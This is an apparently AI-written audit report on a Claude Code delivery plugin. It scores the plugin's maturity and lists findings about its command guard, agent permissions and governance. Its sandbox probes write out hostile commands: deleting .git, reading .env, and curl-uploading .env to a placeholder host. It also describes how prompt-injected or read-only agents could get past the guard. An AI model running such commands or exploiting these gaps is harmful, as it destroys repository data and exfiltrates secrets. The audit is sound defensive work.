# DeliveryIQ independent software factory audit

Generated from [software-factory-audit.json](software-factory-audit.json) by `docs/audits/tools/render-audit.mjs`. Do not edit by hand.

| Item | Value |
| --- | --- |
| Audit date | 2026-12-23 |
| Revision | main a05f509 (merge of PR #26; tree identical to 330010a, on which the suites ran) |
| Installed plugin | deliveryiq@at-digital-labs 0.11.0, user scope (an unused 0.10.0 cache directory is still on disk) |
| Claude Code | 2.1.346 |
| Node / OS | v22.23.4 / Windows 11 Pro 10.0.26300 |
| Reference book | Advanced Claude Code - Professional Edition (Javier Rayon), local PDF read through pdftotext (13,104 lines). Sections used: the rule of two corrections, the handful rule, Diagnosing a Factory by Layers (Table 17.6) and its unattended-chain checklist, 'Not every process needs this' (graph proportionality). |
| Scope | Audit only. No implementation, configuration, issue or pull request was changed. Validation ran in a throwaway git repository under the session scratchpad; GitHub was read only (issue #257). |
| Independence | The auditor (this Claude session) wrote PR #26 the same day: parent delivery mode, the skill consolidation and the validator fix. Criteria resting on that work are marked authoredByAuditor and were given no live credit; they have fixture evidence only. |

## 1. Executive scorecard

- **Conservative score: 56 / 100** (level 3, Agentic Delivery System). Only criteria with runtime or test evidence earn points.
- **Assessed score: 65.8 / 100** (level 4, Managed Software Factory), counting 9 source-only criteria at their rating. The range 56 to 65.8 is the credit that depends on unverified criteria.
- **Evidence coverage: 82.5%** of the weight (40 of 49 criteria). Normalized over covered criteria: 67.8. This is not a verified overall score.
- **Target: 83.2** (level 5, Advanced Software Factory) after the roadmap, if verified.
- **Verdict: READY WITH SIGNIFICANT RESTRICTIONS.** The workflow, gates and tests are solid, and real ERP reviews caught real defects. But on the machine that runs the deliveries the mandatory destructive-command guard is disabled without any warning (F-01), read-only agents can write through the shell (F-03), the guard allows secret reads and uploads (F-02), and no live measurement shows the December bottlenecks are gone. Fixing F-01 moves it to controlled internal use; F-02, F-03, F-04 and one measured benchmark are the bar for production use.
- **Parent issue delivery readiness: 74 / 100** (diagnostic, not part of the maturity score).

| Category | Maximum | Conservative | Assessed | Target | Confidence |
| --- | --- | --- | --- | --- | --- |
| Spec Engineering | 15 | 8.5 | 10 | 12.5 | medium |
| Harness Engineering | 15 | 7.5 | 10 | 12.5 | high |
| Loop Engineering | 15 | 8.5 | 9.5 | 13 | high |
| Graph Engineering | 15 | 10.2 | 10.2 | 12.6 | medium |
| Context and Token Efficiency | 10 | 4.8 | 6.4 | 8 | medium |
| Quality Engineering | 10 | 6.4 | 7.6 | 8.4 | medium |
| Delivery and CI/CD | 5 | 3 | 3.8 | 4 | medium |
| Security and Governance | 5 | 2.4 | 3.2 | 4.2 | high |
| Observability and Performance | 5 | 2.7 | 2.7 | 4 | high |
| Maintainability and Simplicity | 5 | 2 | 2.5 | 4 | high |
| **Total** | 100 | **56** | **65.8** | **83.2** |  |

Category weights are the proposed DeliveryIQ assessment weights from the audit brief, not a framework from the book. Criteria inside a category weigh equally. Evidence levels: **R** Runtime: observed in this audit (sandbox execution, live read-only GitHub, measured timing) or in ledgers of real deliveries on this machine; **T** Deterministic tests: plugin 369/369 and CLI 1,642/1,642 passing on this tree (local and CI on Ubuntu and Windows). Proves script behaviour, not live model behaviour; **S** Source inspection only: implemented, runtime unverified. Earns no points in the conservative score; **U** No evidence.

## 2. Criteria, ratings and deductions

### Spec Engineering (15 points; conservative 8.5, assessed 10)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| S1 | Requirements intake and provider integration | 4 → 4 | R | high | Issue #257 read live through gh GraphQL and normalized by batch-state.mjs tree: 6 completed children skipped, 1 task (#347) with 11 candidate criteria. Azure DevOps intake is fixture-only (no ADO configured). | Azure DevOps hierarchy and Dependency links are not exercised live. | One live ADO parent read. | plugins/deliveryiq/scripts/lib/issue-tree.mjs; plugins/deliveryiq/references/batch-delivery.md#parent-delivery |
| S2 | Acceptance criteria and requirements traceability | 4 → 5 | T | high | task-contract.mjs init maps criteria to checks (max 50), runtime criteria flagged; PR body carries a traceability table and closing references. | Objective verifiability of each criterion is not checked; a vague criterion is accepted. | Reject a criterion with no mapped check or runtime flag at init. | plugins/deliveryiq/scripts/task-contract.mjs; plugins/deliveryiq/scripts/batch-state.mjs (closingRefs, issueSection) |
| S3 | Adaptive specification depth | 4 → 4 | T | medium | classifyRisk raises a tier from files and added symbols, never from wording alone (December F1 fixed); profiles fast, standard and critical size planning. | Planning depth after the fix is not re-measured on a live run. | Measure approval waits on one comparable module. | plugins/deliveryiq/scripts/task-contract.mjs:120-146; plugins/deliveryiq/skills/deliver/SKILL.md (Profiles) |
| S4 | Business decision escalation and scope protection | 2 → 4 | R | medium | addDecision stores every decision as accepted, with no owner, kind or approver. The ERP m30 ledger shows business rules tagged COORDINATOR D-M30-40/41 implemented with no recorded approval. Parent intake does route decision-worded items to the user. | Agents can settle business rules silently. | Decision kind and owner; business decisions by an agent block submit-pr until the user accepts them. | plugins/deliveryiq/scripts/task-contract.mjs:553-560; unexaro/.claude/deliveryiq/erp-delivery/m30-archive/review-staff-b.md; unexaro/.claude/deliveryiq/erp-delivery/STATE.md:522 |
| S5 | Existing functionality and dependency discovery | 3 → 4 | S | medium | repo-analyzer, context manifest, domain-intel assess, verification-registry affected and blast radius are specified; not exercised in this audit. | No runtime evidence that duplicates are detected before implementation. | Fixture: a request for an existing feature stops at analyze. | plugins/deliveryiq/agents/repo-analyzer.md; plugins/deliveryiq/scripts/domain-intel.mjs |
| S6 | Specification versioning | 3 → 4 | T | medium | Contract assumptions and decisions are superseded, not overwritten; events ledger records every change. | No check that the delivered diff still matches the approved plan's scope. | reassess compares changed files with the plan's boundaries and blocks unapproved scope. | plugins/deliveryiq/scripts/task-contract.mjs:534-551 |

### Harness Engineering (15 points; conservative 7.5, assessed 10)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| H1 | Repository context and command discovery | 4 → 4 | T | high | Repo CLAUDE.md 33 lines (3,542 bytes); init and sync build an incremental profile; detect-stack finds commands. | None significant. | Keep. | CLAUDE.md; plugins/deliveryiq/scripts/repo-profile.mjs; plugins/deliveryiq/scripts/detect-stack.mjs |
| H2 | Hooks: bounded, fail-closed, fast | 4 → 5 | R | high | Measured in a sandbox (P50 of 15 runs): hook-guard 54.9 ms, hook-task-state 49.2 ms, completion-guard 53.2 ms, stop-gate 80.6 ms, verify-gate 65.6 ms; a bare Node start is 37.1 ms. Every hook has a timeout; the verify gate fails closed on timeout. | Active-contract path not timed; hook cost is not recorded in the ledger. | Record per-hook duration in the events ledger. | plugins/deliveryiq/hooks/hooks.json; plugins/deliveryiq/scripts/hook-verify-gate.mjs:20-25 |
| H3 | Least-privilege tools per agent | 2 → 4 | S | high | Write and Edit are disallowed for read-only agents, but 8 of 9 keep Bash or PowerShell, including staff-reviewer, security-reviewer and verification-engineer. hook-guard never reads the calling agent, so shell writes pass in autonomous mode. | Book checklist: tools match the step, and the verifier cannot edit. | Guard applies readOnly() to commands from read-only agents. | plugins/deliveryiq/agents/*.md (disallowedTools); plugins/deliveryiq/scripts/hook-guard.mjs |
| H4 | Coexistence with existing .claude configuration | 4 → 4 | T | high | claude-config audit classifies components, reports only real runtime conflicts; repository config may lower but never raise authority. | None significant. | Keep. | plugins/deliveryiq/scripts/claude-config.mjs; plugins/deliveryiq/scripts/lib/permission-policy.mjs:71-73 |
| H5 | Installation and upgrade | 3 → 4 | R | high | Marketplace update 0.10.0 to 0.11.0 worked today. The old 0.10.0 cache stays; ERP helper scripts hard-code .../deliveryiq/0.10.0/scripts, so they keep running old code; a contract.json.<pid>.tmp from a killed write remains. | Upgrades silently leave version-pinned callers behind. | doctor flags scripts that reference a versioned cache path and stale temp files. | unexaro/.claude/deliveryiq/erp-delivery/graph-to-implement.sh:5; ~/.claude/plugins/cache/at-digital-labs/deliveryiq/ |
| H6 | Use of native Claude Code capabilities | 3 → 4 | S | medium | Uses native skills, subagents with maxTurns, disallowedTools, plugin MCP, hooks, per-skill model and effort. Keeps its own permission-mode layer and worktree lifecycle; does not use native sandboxing for network or --max-budget-usd for headless runs. | Network and filesystem confinement are left to the user's settings. | Document and test a native sandbox profile for deliveries. | plugins/deliveryiq/scripts/lib/permission-policy.mjs; plugins/deliveryiq/scripts/worktree.mjs |

### Loop Engineering (15 points; conservative 8.5, assessed 9.5)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| L1 | Bounded attempts and escalation | 4 → 5 | T | high | Per-node maxAttempts (implement 3, test 3, review 2, approve 1), at most 2 recorded resets, batch maxTaskAttempts 3 and maxTaskRetries 2, agent maxTurns 18 to 120. | No time or token budget per node. | Wall-clock budget per node, recorded and enforced by graph-state. | plugins/deliveryiq/scripts/graph-state.mjs:76-88; plugins/deliveryiq/scripts/lib/batch-plan.mjs:19-22 |
| L2 | Repeated-failure detection (rule of two) | 3 → 4 | T | high | Same signature twice blocks a node, but the signature is optional and model-supplied. The completion gate allows 3 identical failures (maxRepeatedFailures 3); the book stops after two. | Detection depends on the model naming the failure. | Derive the signature from the failing check id and exit code; default maxRepeatedFailures 2. | plugins/deliveryiq/scripts/graph-state.mjs:412-419; plugins/deliveryiq/scripts/lib/task-store.mjs:18 |
| L3 | Evidence-based completion | 3 → 5 | R | high | With an active contract, test, verify, review and submit-pr need the registry gate on the current code fingerprint. Without an active contract they accept claims; the ERP graph-close.sh recorded pass evidence for 5 nodes after the fact. | A claim path exists for gated nodes. | Gated nodes refuse claimed evidence whenever no active contract proves it. | plugins/deliveryiq/scripts/graph-state.mjs:322-332; unexaro/.claude/deliveryiq/erp-delivery/graph-close.sh |
| L4 | Checkpoint, resume and idempotency | 3 → 4 | T | medium | Interrupted agents keep work and are not charged an attempt; a resumed batch does not redo finished tasks; duplicate PR refused. December: 65 of 108 tasks needed more than one session (M). | Live resume after the fixes is not measured. | Track resumption success rate in delivery-metrics. | plugins/deliveryiq/tests/batch-state.test.mjs; docs/audits/delivery-performance-audit.md section 4 |
| L5 | Evidence freshness and targeted re-verification | 4 → 4 | T | medium | run --required reuses fresh passes; a localized fix needs only a self re-review. December measured 85 check runs over 7 heads before this fix. | Savings not re-measured. | Before/after benchmark. | plugins/deliveryiq/scripts/verification-registry.mjs:685-700; plugins/deliveryiq/scripts/task-contract.mjs:709,789 |
| L6 | Human gates: deadlines and cancellation | 2 → 4 | S | high | Human approval waits are timed (wait.human.start/end) but have no deadline or overdue rule. December measured 340 min of human-ended gaps. | Book: every human gate needs a deadline and a rule for what happens when it passes. | Adapter deadline; overdue event and status, never auto-approval. | plugins/deliveryiq/scripts/graph-state.mjs:399-402,466-468 |

### Graph Engineering (15 points; conservative 10.2, assessed 10.2)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| G1 | Adaptive routing and skip rules | 4 → 4 | T | high | One graph serves fast, standard and critical; skips are allowed only by rule (lightweight contract, no runtime criteria, no CI). | None significant. | Keep. | plugins/deliveryiq/scripts/graph-state.mjs:335-350 |
| G2 | Parallelism and resource-aware concurrency | 3 → 4 | T | medium | maxParallel 2 and a heavy-job lock exist. The lock is advisory (skills and the Stop hook use it; no PreToolUse enforcement). December measured ~296 min of low-memory pauses. | Contention can recur when an agent skips the lock. | Guard asks before an unlocked heavy command while another holds the lock. | plugins/deliveryiq/scripts/heavy-job.mjs; plugins/deliveryiq/scripts/batch-state.mjs:464 |
| G3 | Single-writer integration and conflict detection | 4 → 4 | T | high | integrate is the single writer; overlapping paths are detected; a conflict changes nothing and can be retried. | None significant. | Keep. | plugins/deliveryiq/tests/batch-state.test.mjs |
| G4 | Parent and batch orchestration (written by the auditor) | 4 → 5 | T | medium | One batch per parent, task branches, parallel worktrees, one PR, duplicate refusal, derived stages. Fixture-tested; never run end to end on a live parent. | No live end-to-end delivery; written by the auditor. | One live parent delivery reviewed by someone else. | plugins/deliveryiq/scripts/lib/batch-plan.mjs; plugins/deliveryiq/scripts/batch-state.mjs |
| G5 | Graph proportionality and state ownership | 2 → 4 | R | high | One delivery writes up to 7 state stores (graph-state, task-contract, verification-registry, task-checkpoint, batch-state, handoff-state, completion-state). In the ERP module runs the coordinator drove the work outside the graph and scripted 13-node bookkeeping afterwards (graph-to-implement.sh, graph-close.sh). | Book: a graph earns its upkeep only with real branching, parallelism, approval or recovery. | Derive gated-node status from contract and registry; one command advances a node. | plugins/deliveryiq/scripts/; unexaro/.claude/deliveryiq/erp-delivery/graph-close.sh; unexaro/.claude/deliveryiq/events.jsonl (8 events, one workflow) |

### Context and Token Efficiency (10 points; conservative 4.8, assessed 6.4)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| C1 | Always-loaded footprint | 4 → 4 | R | high | Measured: 14 model-invocable skill descriptions 3,030 bytes, 12 agent descriptions 2,292 bytes; about 1.3 k tokens at bytes/4 (estimate). | None significant for DeliveryIQ itself. | Keep. | plugins/deliveryiq/skills/*/SKILL.md; plugins/deliveryiq/agents/*.md |
| C2 | Progressive disclosure | 4 → 4 | S | high | 26 references (141.6 KB) load on demand; deliver SKILL.md 10.5 KB loads on invocation and names when to read each reference. | task-contract.md is 21 KB and read for several unrelated questions. | Split task-contract.md by question. | plugins/deliveryiq/skills/deliver/SKILL.md:14 |
| C3 | Reuse of discovered knowledge | 3 → 4 | T | medium | Incremental repo profile, context manifest and evidence reuse exist. | Reuse across agents in a live run is unmeasured. | Count repeated reads per run in delivery-metrics. | plugins/deliveryiq/scripts/repo-profile.mjs; plugins/deliveryiq/references/context-manifest.md |
| C4 | Measured token efficiency in live delivery | 2 → 4 | R | medium | Last measurement (December, before PRs #23-#26): 0.86 M output and 105 M cache-read tokens per landed task; progress cron alone was 53% of main-thread cache reads. The cron is gone; nothing since is measured. | Only a pre-remediation baseline exists. | Measure one comparable module with delivery-metrics and batch-state metrics. | docs/audits/delivery-performance-audit.md section 4 and 11 |
| C5 | Delegation economy | 3 → 4 | R | medium | Fast profile works inline (handful rule). December measured 10-14 agents for a medium task; m30 used 6 review passes plus fix builders. | Fan-out on large modules is not budgeted. | Agent-count budget per profile, reported by status. | plugins/deliveryiq/skills/deliver/SKILL.md (Profiles); unexaro/.claude/deliveryiq/erp-delivery/m30-archive/ |

### Quality Engineering (10 points; conservative 6.4, assessed 7.6)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| Q1 | Risk-based test selection and test integrity | 4 → 4 | T | high | verification-registry affected maps files to required checks and targeted hints; testing policy forbids weakening; a bug fix shows its regression test failing first. | Full-suite use in live runs not re-measured (December P50 36.8 min per task). | Benchmark. | plugins/deliveryiq/skills/test/SKILL.md; plugins/deliveryiq/references/testing.md |
| Q2 | Independent review effectiveness | 4 → 4 | R | high | m30: staff review B failed with 6 blocking defects (one critical: every approval returned 409), the finance review raised 4 blocking accounting defects; the final gate then passed. December: 0 of 3 rounds came back clean. | Cost per review pass is high on large modules. | Keep; measure cost per blocking finding. | unexaro/.claude/deliveryiq/erp-delivery/m30-archive/review-*.md; unexaro/.claude/deliveryiq/erp-delivery/m30-archive/final-gate.log |
| Q3 | Runtime verification of acceptance criteria | 3 → 4 | S | medium | verification-engineer runs only for criteria marked runtime: true and reuses fresh build evidence. | Not exercised in this audit. | Fixture run against a sample app. | plugins/deliveryiq/agents/verification-engineer.md; plugins/deliveryiq/skills/verify/SKILL.md |
| Q4 | DeliveryIQ's own test suite | 5 → 5 | R | high | 369 plugin and 1,642 CLI tests pass locally and in CI on Ubuntu and Windows; the validator scans for token-shaped literals. | None. | Keep. | plugins/deliveryiq/tests/; packages/cli/tests/; .github/workflows |
| Q5 | Review proportionality | 3 → 4 | R | medium | Fast gets a labeled self-review, standard one staff pass, critical staff plus security; large batches add per-area passes. m30 ran 6 passes, 1 failed. | Domain passes are not merged when a diff is small enough. | Merge domain checklists into one pass below a size threshold; measure. | plugins/deliveryiq/skills/review/SKILL.md; plugins/deliveryiq/scripts/batch-state.mjs (review-plan) |

### Delivery and CI/CD (5 points; conservative 3, assessed 3.8)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| D1 | Git safety and branch handling | 4 → 4 | R | high | Sandbox: force-push denied; a push to main asks in autonomous mode; feature branches only. | Deletion inside the repository is not guarded (see security). | Keep. | plugins/deliveryiq/scripts/hook-guard.mjs:24-36,84 |
| D2 | PR lifecycle and duplicate prevention (written by the auditor) | 4 → 4 | T | medium | delivered refuses a second PR number for a batch (--replace after a closed PR); next tells a resumed run to update the recorded PR. | Single-task runs rely on the instruction to check gh pr list. | graph-state submit-pr records the PR and refuses a second one too. | plugins/deliveryiq/scripts/batch-state.mjs (markDelivered) |
| D3 | CI integration and recovery | 3 → 4 | S | medium | monitor-pipeline is bounded (ci.monitorTimeoutMinutes) and skipped without CI; failures follow back-edges. | No CI failure was exercised in this audit. | Fixture: failed required check returns to implement with targeted checks. | plugins/deliveryiq/skills/submit-pr/SKILL.md:7; plugins/deliveryiq/scripts/graph-state.mjs:86 |
| D4 | Issue closure and safe cleanup | 4 → 4 | T | high | landed reports issues still open and never closes them; worktree cleanup keeps worktrees with unique work. | None significant. | Keep. | plugins/deliveryiq/scripts/worktree.mjs; plugins/deliveryiq/scripts/lib/workspaces.mjs |

### Security and Governance (5 points; conservative 2.4, assessed 3.2)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| X1 | Destructive-operation protection | 2 → 4 | R | high | On this machine the guard is off: ~/.claude/settings.json sets DELIVERYIQ_DISABLE_DESTRUCTIVE_GUARD=1 and DELIVERYIQ_PERMISSION_MODE=unrestricted, and nothing reports it. With the guard on, its 11 patterns still allow rm -rf .git and rm -rf src. | A mandatory control is silently disabled and narrow when enabled. | Warn at SessionStart and in doctor; guard recursive deletes of tracked paths. | ~/.claude/settings.json:72-73; plugins/deliveryiq/scripts/hook-guard.mjs:24-46 |
| X2 | Prompt-injection resistance and authority | 4 → 4 | T | high | Issue, repository and handoff text never grant; repository config can only lower the mode; handoffs arriving through commits are untrusted. | Instruction-level defences only for agent behaviour. | Keep; pair with H3. | plugins/deliveryiq/scripts/lib/permission-policy.mjs; plugins/deliveryiq/tests/ |
| X3 | Least privilege for autonomous execution | 2 → 4 | R | high | Sandbox with the guard on: curl -d @.env to an external host and cat .env are allowed; read-only agents keep a shell. The default autonomous mode commits, pushes and opens PRs without asking. | No egress or secret-read control in the plugin. | Ask before network uploads and shell reads of secret files; rely on a native sandbox for egress. | plugins/deliveryiq/scripts/hook-guard.mjs:21; plugins/deliveryiq/agents/*.md |
| X4 | Secrets and redaction | 4 → 4 | T | high | Validator scans every plugin file for token-shaped literals; redaction tests; the GitHub MCP header is a placeholder (checked without printing). | None significant. | Keep. | plugins/deliveryiq/scripts/validate-plugin.mjs; plugins/deliveryiq/.mcp.json |
| X5 | Supply chain | 4 → 5 | S | high | Plugin and CLI have zero npm dependencies. The Azure DevOps MCP starts with npx -y @azure-devops/mcp, unpinned. | Unpinned runtime download for ADO users. | Pin @azure-devops/mcp to an exact version. | package.json; packages/cli/package.json; plugins/deliveryiq/scripts/ado-mcp.mjs:68 |

### Observability and Performance (5 points; conservative 2.7, assessed 2.7)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| O1 | Ledgers and metrics reporting | 4 → 4 | T | high | Event ledgers per store; delivery-metrics report labels every number measured, estimated or unavailable; batch-state metrics reads token usage from transcripts. | None significant. | Keep. | plugins/deliveryiq/scripts/delivery-metrics.mjs; plugins/deliveryiq/scripts/delivery-events.mjs |
| O2 | Live performance baseline after remediation | 2 → 4 | R | high | One manual measured baseline (December); no comparable measurement after PRs #23-#26, so every claimed improvement is unverified. | Improvements are claims. | Run the documented before/after benchmark. | docs/audits/delivery-performance-audit.md section 16 |
| O3 | Cost instrumentation of hooks, gates and agents | 2 → 4 | R | medium | Hook and gate durations are not recorded; this audit measured them by hand. No usage counts per skill or agent, so unused components cannot be identified. | Cannot rank components by actual use. | Append hook duration and skill or agent start events to the ledger. | plugins/deliveryiq/scripts/delivery-events.mjs |

### Maintainability and Simplicity (5 points; conservative 2, assessed 2.5)

| ID | Criterion | Rating | Evidence | Confidence | Basis | Deduction | Next level | References |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| M1 | Plugin modularity and testability | 4 → 4 | T | high | 49 scripts (14,984 lines) with lib modules; 36 test files; zero dependencies; Windows and Ubuntu CI. | handoff-state.mjs (1,381 lines) is the largest script for a secondary concern. | Simplify handoff. | plugins/deliveryiq/scripts/; plugins/deliveryiq/tests/ |
| M2 | Single implementation of each responsibility | 1 → 4 | R | high | The preview CLI (32,281 source and 32,458 test lines, simulated execution) re-implements the graph, guard, worktrees, ledger, hooks and skill routing. Its shell classifier is 2,831 lines against the plugin's 351 for the same rule. A December commit fixed a stale-evidence divergence between them. | Two factories to keep correct; the larger one delivers nothing yet. | Freeze CLI features; one source for shared rules. | packages/cli/src/runtime/; packages/cli/src/runtime/shell-classify.mjs; plugins/deliveryiq/scripts/lib/command-intent.mjs; git log: 'test(cli): stale-evidence divergence is fixed in the plugin; assert parity' |
| M3 | Component count proportional to need | 2 → 4 | S | medium | 25 skills, 12 agents, 9 hook entries, 49 scripts, 7 state stores. Overlaps remain: complete-project vs batch delivery, github-task vs ado-task, handoff vs task-checkpoint vs native resume. | No usage data to justify each component. | Consolidate the overlaps after usage counts exist. | plugins/deliveryiq/skills/; plugins/deliveryiq/scripts/ |
| M4 | Documentation accuracy | 3 → 4 | R | high | check-docs passes (25 skills, 12 agents) and the site builds with broken-link failure on. README skill and agent counts were wrong until 2026-12-23. | Counts and claims are not checked. | check-docs asserts the README counts. | website/scripts/check-docs.mjs; README.md |

## 3. Findings

| ID | Severity | Category | Title | Action | Effort | Confidence |
| --- | --- | --- | --- | --- | --- | --- |
| F-01 | P0 | Security and Governance | The mandatory destructive-command guard is disabled machine-wide, and nothing says so | ENHANCE | S | high |
| F-02 | P1 | Security and Governance | The guard allows deleting the repository, reading secrets through the shell and uploading files | ENHANCE | M | high |
| F-03 | P1 | Harness Engineering | Read-only agents, including the verifier, can change files through the shell | ENHANCE | M | high |
| F-04 | P1 | Spec Engineering | Business decisions are accepted silently, with no owner or approver | ENHANCE | M | medium |
| F-05 | P1 | Loop Engineering | Gated nodes accept claimed evidence when no active contract exists | SIMPLIFY | S | high |
| F-06 | P1 | Maintainability and Simplicity | A second, larger implementation of the factory in the preview CLI | DEFER | L | high |
| F-07 | P1 | Graph Engineering | Seven state stores per delivery; the graph is used as paperwork on large runs | SIMPLIFY | L | high |
| F-08 | P1 | Observability and Performance | No live measurement since the December baseline | ENHANCE | M | high |
| F-09 | P2 | Loop Engineering | Human gates have no deadline or overdue rule | ENHANCE | S | high |
| F-10 | P2 | Loop Engineering | Repeated-failure detection depends on the model and allows three identical failures | ENHANCE | S | high |
| F-11 | P2 | Harness Engineering | Upgrades leave version-pinned callers and temp files behind | ENHANCE | S | high |
| F-12 | P2 | Graph Engineering | The heavy-job lock is advisory | ENHANCE | M | medium |
| F-13 | P2 | Context and Token Efficiency | Unrelated globally enabled plugins load into every delivery session and agent | REPLACE | S | medium |
| F-14 | P2 | Spec Engineering | Risk symbols cover a fixed set of stacks | ENHANCE | S | medium |
| F-15 | P2 | Quality Engineering | Review fan-out on large modules is not budgeted | SIMPLIFY | M | low |
| F-16 | P2 | Context and Token Efficiency | Graph bookkeeping costs a model turn per call | SIMPLIFY | S | medium |
| F-17 | P3 | Maintainability and Simplicity | Overlapping skills and no usage data to prune them | CONSOLIDATE | M | medium |
| F-18 | P3 | Security and Governance | Unpinned Azure DevOps MCP download | ENHANCE | S | high |

### F-01 — The mandatory destructive-command guard is disabled machine-wide, and nothing says so

| Field | Detail |
| --- | --- |
| Severity / category | P0 / Security and Governance |
| Component | hook-guard, completion-guard, user settings |
| Current behavior | ~/.claude/settings.json sets DELIVERYIQ_DISABLE_DESTRUCTIVE_GUARD=1 and DELIVERYIQ_PERMISSION_MODE=unrestricted for every session, including ERP deliveries. hook-guard and completion-guard return early on the variable; SessionStart, status and doctor never mention it. This audit's own session ran unguarded. |
| Expected behavior | A disabled mandatory control is visible at session start and in doctor, recorded on the contract, and refused for critical-profile deliveries. |
| Evidence | env shows both variables; settings.json lines 72-73; sandbox probe with the session environment allowed rm -rf .git, git push origin HEAD:main and curl -d @.env; the same probe with a clean environment asked before the push to main. |
| Files | ~/.claude/settings.json:72-73; plugins/deliveryiq/scripts/hook-guard.mjs:41,52,84,95; plugins/deliveryiq/scripts/completion-guard.mjs:76 |
| Root cause | An escape hatch for development was set globally; the plugin treats it as silent. |
| Operational impact | Any delivery on this machine can delete history or push without DeliveryIQ's guard; only Claude Code's own permission rules remain. |
| Security | Removes the plugin's last line against destructive commands. |
| Recommended solution | User: remove both variables from global settings (keep them for a sandbox profile only). Plugin: SessionStart and doctor print a warning when either is set; task-contract records guard: disabled; deliver refuses the critical profile and autonomous pushes while it is disabled unless the user confirms in the session. |
| Alternatives | Remove the variable entirely and rely on native permission modes for emergencies. |
| Trade-offs | Slightly more friction for plugin developers testing the guard. |
| Effort | S |
| Depends on | none |
| Expected improvement | Guard state is never unknown; the measured unguarded state ends. |
| Confidence | high |
| Acceptance criteria | - With the variable set, SessionStart output contains a warning naming it<br>- doctor reports FAIL for a disabled guard<br>- A critical-profile deliver refuses to start with the guard disabled unless confirmed in-session<br>- Test covers each case |

### F-02 — The guard allows deleting the repository, reading secrets through the shell and uploading files

| Field | Detail |
| --- | --- |
| Severity / category | P1 / Security and Governance |
| Component | hook-guard |
| Current behavior | BLOCKED_PATTERNS blocks rm -rf only for /, ~, ., .. and $HOME. With the guard on, rm -rf .git, rm -rf src, cat .env and curl -s -d @.env https://example.invalid/x were all allowed. |
| Expected behavior | Recursive deletion of .git or tracked directories, shell reads of secret files and outbound uploads ask in autonomous mode. |
| Evidence | Sandbox probe with a clean environment, 2026-12-23. |
| Files | plugins/deliveryiq/scripts/hook-guard.mjs:21-36; plugins/deliveryiq/scripts/lib/command-intent.mjs |
| Root cause | A fixed regex denylist tuned to a few catastrophic forms. |
| Operational impact | Data loss of unpushed history; exfiltration of local secrets by a prompt-injected agent. |
| Security | Exfiltration path from untrusted issue or diff text. |
| Recommended solution | Use the existing command parser: ask for rm/Remove-Item -r on any target that is .git or contains tracked files; ask for shell reads of .env*, key and credential files (TRIGGERS already names them); ask for network writes (curl -d/-F/-T/--data*, wget --post*, Invoke-WebRequest/RestMethod with -Method Post/Put or -InFile). |
| Alternatives | Native sandbox with a network allowlist and permission deny rules; keep the plugin rules as a second layer. |
| Trade-offs | Some legitimate uploads (artifact publishing) will ask. |
| Effort | M |
| Depends on | F-01 |
| Expected improvement | The four probed commands ask or deny. |
| Confidence | high |
| Acceptance criteria | - rm -rf .git, rm -rf src (tracked), cat .env and curl -d @.env each produce ask or deny in autonomous mode<br>- rm -rf node_modules (untracked) still passes<br>- Tests cover Bash and PowerShell forms |

### F-03 — Read-only agents, including the verifier, can change files through the shell

| Field | Detail |
| --- | --- |
| Severity / category | P1 / Harness Engineering |
| Component | agents, hook-guard |
| Current behavior | architect, repo-analyzer, staff-reviewer, security-reviewer, failure-analyst, scaffold-architect, scaffold-auditor and verification-engineer disallow Write and Edit but keep Bash or PowerShell; pr-engineer keeps a shell by design. hook-guard does not read which agent calls it. |
| Expected behavior | A read-only role runs only read-only commands (the book's checklist: tools match the step; the verifier cannot edit). |
| Evidence | Agent frontmatter; no agent_type handling in hook-guard.mjs. |
| Files | plugins/deliveryiq/agents/*.md; plugins/deliveryiq/scripts/hook-guard.mjs |
| Root cause | Read-only is expressed as a tool list, and the shell is a write-capable tool. |
| Operational impact | A reviewer reading a hostile diff can modify the code it reviews. |
| Security | Breaks implementer/verifier separation. |
| Recommended solution | If the PreToolUse payload of Claude Code 2.1.346 identifies the subagent (verify agent_type or agent_id), apply readOnly() to commands from the read-only agents and deny others. If it does not, remove the shell from agents that do not need one and give the rest a read-only command allowlist in their instructions plus a test-only allowance for running checks. |
| Alternatives | Run reviewers with a native plan or read-only permission mode if subagents support it (unverified). |
| Trade-offs | Reviewers that run tests need an allowlist for the registry command. |
| Effort | M |
| Depends on | none |
| Expected improvement | No read-only agent can write. |
| Confidence | high |
| Acceptance criteria | - Hook payload with a read-only agent and 'echo x > f' is denied<br>- The same agent may run git diff and verification-registry.mjs gate<br>- Documented which payload field identifies the agent, checked against the installed version |

### F-04 — Business decisions are accepted silently, with no owner or approver

| Field | Detail |
| --- | --- |
| Severity / category | P1 / Spec Engineering |
| Component | task-contract |
| Current behavior | addDecision stores status accepted with no kind, owner or approver. ERP m30 implemented coordinator business rules (D-M30-40, D-M30-41) with no recorded approval in the DeliveryIQ ledger. |
| Expected behavior | Business decisions taken by an agent stay proposed until the user accepts them, and the PR lists them. |
| Evidence | task-contract.mjs:553-560; STATE.md:522; review-staff-b.md B4, S1. |
| Files | plugins/deliveryiq/scripts/task-contract.mjs:553-560; unexaro/.claude/deliveryiq/erp-delivery/STATE.md |
| Root cause | Decision records were designed for technical choices. |
| Operational impact | Product behaviour can change without the owner's decision. |
| Security | Governance: unauthorized scope change. |
| Recommended solution | decision add --kind business\|technical --by user\|agent; business+agent is proposed; gate stage final blocks while any proposed business decision is open; pr-body lists business decisions with their status. |
